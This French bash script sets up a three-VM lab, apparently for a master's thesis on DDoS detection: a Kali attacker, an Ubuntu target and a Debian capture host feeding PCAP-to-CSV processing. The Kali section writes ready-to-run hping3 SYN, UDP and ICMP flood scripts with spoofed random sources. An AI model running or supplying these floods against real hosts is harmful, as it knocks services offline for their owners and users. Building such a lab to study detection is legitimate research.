#!/bin/bash
"""
Scripts de configuration pour les machines virtuelles
À exécuter sur chaque VM selon son rôle
"""

# =============================================================================
# SCRIPT POUR KALI LINUX (Machine d'attaque)
# =============================================================================

setup_kali() {
    echo "=== Configuration Kali Linux pour attaques DDoS ==="
    
    # Mise à jour du système
    sudo apt update && sudo apt upgrade -y
    
    # Installation des outils d'attaque
    sudo apt install -y hping3 nmap masscan scapy python3-scapy
    
    # Installation des outils réseau
    sudo apt install -y iptables-persistent netcat-traditional
    
    # Configuration réseau
    echo "# Configuration pour attaques DDoS" | sudo tee -a /etc/sysctl.conf
    echo "net.core.somaxconn = 65535" | sudo tee -a /etc/sysctl.conf
    echo "net.core.netdev_max_backlog = 5000" | sudo tee -a /etc/sysctl.conf
    
    # Script d'attaque SYN Flood
    cat << 'EOF' > /home/user/syn_flood.sh
#!/bin/bash
TARGET_IP=$1
TARGET_PORT=${2:-80}
DURATION=${3:-60}

echo "Lancement attaque SYN Flood vers $TARGET_IP:$TARGET_PORT pendant ${DURATION}s"
timeout $DURATION hping3 -c 10000 -d 120 -S -w 64 -p $TARGET_PORT --flood --rand-source $TARGET_IP
echo "Attaque SYN Flood terminée"
EOF
    
    # Script d'attaque UDP Flood
    cat << 'EOF' > /home/user/udp_flood.sh
#!/bin/bash
TARGET_IP=$1
TARGET_PORT=${2:-53}
DURATION=${3:-60}

echo "Lancement attaque UDP Flood vers $TARGET_IP:$TARGET_PORT pendant ${DURATION}s"
timeout $DURATION hping3 -2 -c 10000 -d 120 -p $TARGET_PORT --flood --rand-source $TARGET_IP
echo "Attaque UDP Flood terminée"
EOF
    
    # Script d'attaque ICMP Flood
    cat << 'EOF' > /home/user/icmp_flood.sh
#!/bin/bash
TARGET_IP=$1
DURATION=${2:-60}

echo "Lancement attaque ICMP Flood vers $TARGET_IP pendant ${DURATION}s"
timeout $DURATION hping3 -1 -c 10000 --flood --rand-source $TARGET_IP
echo "Attaque ICMP Flood terminée"
EOF
    
    # Script d'arrêt d'urgence
    cat << 'EOF' > /home/user/stop_attacks.sh
#!/bin/bash
echo "Arrêt de toutes les attaques..."
sudo pkill -f hping3
sudo pkill -f nmap
sudo pkill -f masscan
echo "Toutes les attaques arrêtées"
EOF
    
    # Rendre les scripts exécutables
    chmod +x /home/user/*.sh
    
    echo "Kali Linux configuré avec succès"
    echo "Scripts disponibles:"
    echo "  - /home/user/syn_flood.sh <target_ip> [port] [duration]"
    echo "  - /home/user/udp_flood.sh <target_ip> [port] [duration]" 
    echo "  - /home/user/icmp_flood.sh <target_ip> [duration]"
    echo "  - /home/user/stop_attacks.sh"
}

# =============================================================================
# SCRIPT POUR UBUNTU (Machine cible)  
# =============================================================================

setup_ubuntu() {
    echo "=== Configuration Ubuntu comme cible DDoS ==="
    
    # Mise à jour du système
    sudo apt update && sudo apt upgrade -y
    
    # Installation des services cibles
    sudo apt install -y apache2 nginx openssh-server bind9
    
    # Configuration Apache
    sudo systemctl enable apache2
    sudo systemctl start apache2
    
    # Page web de test
    cat << 'EOF' | sudo tee /var/www/html/index.html
<!DOCTYPE html>
<html>
<head>
    <title>Ubuntu Target Server</title>
</head>
<body>
    <h1>Ubuntu DDoS Target Server</h1>
    <p>Cette machine sert de cible pour les tests d'attaque DDoS</p>
    <p>Services actifs:</p>
    <ul>
        <li>Apache (port 80)</li>
        <li>SSH (port 22)</li>
        <li>DNS (port 53)</li>
    </ul>
</body>
</html>
EOF
    
    # Configuration de monitoring
    sudo apt install -y htop iotop nethogs
    
    # Script de monitoring
    cat << 'EOF' > /home/user/monitor_attack.sh
#!/bin/bash
LOG_FILE="/var/log/ddos-target/attack_$(date +%Y%m%d_%H%M%S).log"
mkdir -p /var/log/ddos-target

echo "Démarrage monitoring d'attaque DDoS - $(date)" | tee -a $LOG_FILE
echo "Appuyez sur Ctrl+C pour arrêter"

while true; do
    echo "=== $(date) ===" >> $LOG_FILE
    
    # Connexions réseau
    echo "Connexions actives:" >> $LOG_FILE
    netstat -an | grep :80 | wc -l >> $LOG_FILE
    
    # Utilisation CPU/RAM
    echo "CPU/RAM:" >> $LOG_FILE
    top -bn1 | grep "load average" >> $LOG_FILE
    free -h | head -2 >> $LOG_FILE
    
    # Trafic réseau
    echo "Trafic réseau:" >> $LOG_FILE
    cat /proc/net/dev | grep eth0 >> $LOG_FILE
    
    echo "" >> $LOG_FILE
    sleep 5
done
EOF
    
    # Script de récupération post-attaque
    cat << 'EOF' > /home/user/recover_after_attack.sh
#!/bin/bash
echo "Récupération post-attaque DDoS..."

# Redémarrer les services
sudo systemctl restart apache2
sudo systemctl restart nginx
sudo systemctl restart bind9

# Nettoyer les connexions
sudo iptables -F
sudo iptables -X

# Vérifier les services
echo "État des services:"
sudo systemctl status apache2 --no-pager -l
sudo systemctl status nginx --no-pager -l

echo "Récupération terminée"
EOF
    
    chmod +x /home/user/*.sh
    
    # Configuration sysctl pour résister aux attaques
    echo "# Protection contre les attaques DDoS" | sudo tee -a /etc/sysctl.conf
    echo "net.core.rmem_default = 262144" | sudo tee -a /etc/sysctl.conf
    echo "net.core.rmem_max = 16777216" | sudo tee -a /etc/sysctl.conf
    echo "net.core.wmem_default = 262144" | sudo tee -a /etc/sysctl.conf
    echo "net.core.wmem_max = 16777216" | sudo tee -a /etc/sysctl.conf
    echo "net.ipv4.tcp_rmem = 4096 65536 16777216" | sudo tee -a /etc/sysctl.conf
    echo "net.ipv4.tcp_wmem = 4096 65536 16777216" | sudo tee -a /etc/sysctl.conf
    echo "net.core.netdev_max_backlog = 5000" | sudo tee -a /etc/sysctl.conf
    echo "net.ipv4.tcp_no_metrics_save = 1" | sudo tee -a /etc/sysctl.conf
    
    sudo sysctl -p
    
    echo "Ubuntu configuré comme cible DDoS"
    echo "Services actifs: Apache (80), SSH (22), DNS (53)"
    echo "Scripts disponibles:"
    echo "  - /home/user/monitor_attack.sh"
    echo "  - /home/user/recover_after_attack.sh"
}

# =============================================================================
# SCRIPT POUR DEBIAN (Machine superviseur)
# ============================================================================= 

setup_debian() {
    echo "=== Configuration Debian comme superviseur réseau ==="
    
    # Mise à jour du système
    sudo apt update && sudo apt upgrade -y
    
    # Installation des outils de capture
    sudo apt install -y tcpdump wireshark-common tshark
    sudo apt install -y python3 python3-pip python3-venv
    
    # Installation des dépendances Python
    sudo pip3 install scapy pandas watchdog paramiko
    
    # Créer l'environnement de travail
    sudo mkdir -p /opt/ddos-detection/{scripts,output,logs}
    sudo chmod 755 /opt/ddos-detection
    sudo chmod 777 /opt/ddos-detection/output
    sudo chmod 777 /opt/ddos-detection/logs
    
    # Copier le script de conversion PCAP (à adapter)
    echo "#!/usr/bin/env python3" | sudo tee /opt/ddos-detection/scripts/pcap_converter.py
    echo "# Script de conversion PCAP vers CSV" | sudo tee -a /opt/ddos-detection/scripts/pcap_converter.py
    echo "# Ce fichier doit être remplacé par le script complet" | sudo tee -a /opt/ddos-detection/scripts/pcap_converter.py
    
    # Script de capture automatique
    cat << 'EOF' | sudo tee /opt/ddos-detection/scripts/auto_capture.sh
#!/bin/bash

INTERFACE=${1:-eth0}
DURATION=${2:-300}
OUTPUT_DIR="/opt/ddos-detection/output"

TIMESTAMP=$(date +%Y%m%d_%H%M%S)
CAPTURE_FILE="$OUTPUT_DIR/capture_${TIMESTAMP}.pcap"

echo "Démarrage capture sur $INTERFACE pendant ${DURATION}s"
echo "Fichier: $CAPTURE_FILE"

# Démarrer tcpdump
sudo timeout $DURATION tcpdump -i $INTERFACE -w $CAPTURE_FILE

echo "Capture terminée: $CAPTURE_FILE"

# Traitement automatique
if [ -f "$CAPTURE_FILE" ]; then
    echo "Lancement traitement PCAP..."
    python3 /opt/ddos-detection/scripts/pcap_converter.py --single-file $CAPTURE_FILE --output-dir $OUTPUT_DIR
    echo "Traitement terminé"
fi
EOF
    
    # Script de surveillance continue
    cat << 'EOF' | sudo tee /opt/ddos-detection/scripts/continuous_monitoring.sh
#!/bin/bash

INTERFACE=${1:-eth0}
INTERVAL=${2:-60}  # Intervalle en secondes
OUTPUT_DIR="/opt/ddos-detection/output"

echo "Démarrage surveillance continue sur $INTERFACE"
echo "Intervalle: ${INTERVAL}s"
echo "Répertoire de sortie: $OUTPUT_DIR"

while true; do
    TIMESTAMP=$(date +%Y%m%d_%H%M%S)
    CAPTURE_FILE="$OUTPUT_DIR/monitor_${TIMESTAMP}.pcap"
    
    echo "[$(date)] Nouvelle capture: $CAPTURE_FILE"
    
    # Capture de $INTERVAL secondes
    sudo timeout $INTERVAL tcpdump -i $INTERFACE -w $CAPTURE_FILE
    
    # Traitement si le fichier n'est pas vide
    if [ -s "$CAPTURE_FILE" ]; then
        echo "[$(date)] Traitement de $CAPTURE_FILE"
        python3 /opt/ddos-detection/scripts/pcap_converter.py --single-file $CAPTURE_FILE --output-dir $OUTPUT_DIR
    else
        echo "[$(date)] Fichier vide, suppression"
        rm -f $CAPTURE_FILE
    fi
    
    sleep 5  # Pause entre les captures
done
EOF
    
    # Script de transfert vers Windows
    cat << 'EOF' | sudo tee /opt/ddos-detection/scripts/transfer_data.sh
#!/bin/bash

WINDOWS_IP=${1:-192.168.1.100}
WINDOWS_USER=${2:-Sanou}
WINDOWS_PATH="/cygdrive/c/Users/Sanou/Documents/MEMOIRE_M2/données/incoming/"
SOURCE_DIR="/opt/ddos-detection/output"

echo "Transfert des données vers Windows: $WINDOWS_IP"

# Transférer tous les fichiers CSV récents
find $SOURCE_DIR -name "*.csv" -mmin -60 | while read file; do
    echo "Transfert: $(basename $file)"
    scp "$file" "$WINDOWS_USER@$WINDOWS_IP:$WINDOWS_PATH"
    
    if [ $? -eq 0 ]; then
        echo "Succès: $(basename $file)"
        # Optionnel: archiver le fichier transféré
        mv "$file" "$SOURCE_DIR/sent/"
    else
        echo "Échec: $(basename $file)"
    fi
done

echo "Transfert terminé"
EOF
    
    # Rendre les scripts exécutables
    sudo chmod +x /opt/ddos-detection/scripts/*.sh
    sudo chmod +x /opt/ddos-detection/scripts/*.py
    
    # Service systemd pour monitoring continu (optionnel)
    cat << 'EOF' | sudo tee /etc/systemd/system/ddos-monitor.service
[Unit]
Description=DDoS Detection Continuous Monitoring
After=network.target

[Service]
Type=simple
User=root
WorkingDirectory=/opt/ddos-detection
ExecStart=/opt/ddos-detection/scripts/continuous_monitoring.sh eth0 60
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF
    
    sudo systemctl daemon-reload
    
    # Configuration réseau pour capture
    echo "# Configuration pour capture réseau" | sudo tee -a /etc/sysctl.conf
    echo "net.core.rmem_max = 134217728" | sudo tee -a /etc/sysctl.conf
    echo "net.core.rmem_default = 67108864" | sudo tee -a /etc/sysctl.conf
    
    sudo sysctl -p
    
    echo "Debian configuré comme superviseur réseau"
    echo "Scripts disponibles:"
    echo "  - /opt/ddos-detection/scripts/auto_capture.sh <interface> <duration>"
    echo "  - /opt/ddos-detection/scripts/continuous_monitoring.sh <interface> <interval>"
    echo "  - /opt/ddos-detection/scripts/transfer_data.sh <windows_ip> <user>"
    echo ""
    echo "Service systemd disponible:"
    echo "  sudo systemctl start ddos-monitor    # Démarrer monitoring"
    echo "  sudo systemctl enable ddos-monitor   # Activer au démarrage"
}

# =============================================================================
# SCRIPT PRINCIPAL
# =============================================================================

case "$1" in
    "kali")
        setup_kali
        ;;
    "ubuntu")  
        setup_ubuntu
        ;;
    "debian")
        setup_debian
        ;;
    *)
        echo "Usage: $0 {kali|ubuntu|debian}"
        echo ""
        echo "Configurations disponibles:"
        echo "  kali   - Configure Kali Linux comme machine d'attaque"
        echo "  ubuntu - Configure Ubuntu comme machine cible"  
        echo "  debian - Configure Debian comme superviseur réseau"
        echo ""
        echo "Exemple:"
        echo "  bash vm_setup_scripts.sh kali"
        exit 1
        ;;
esac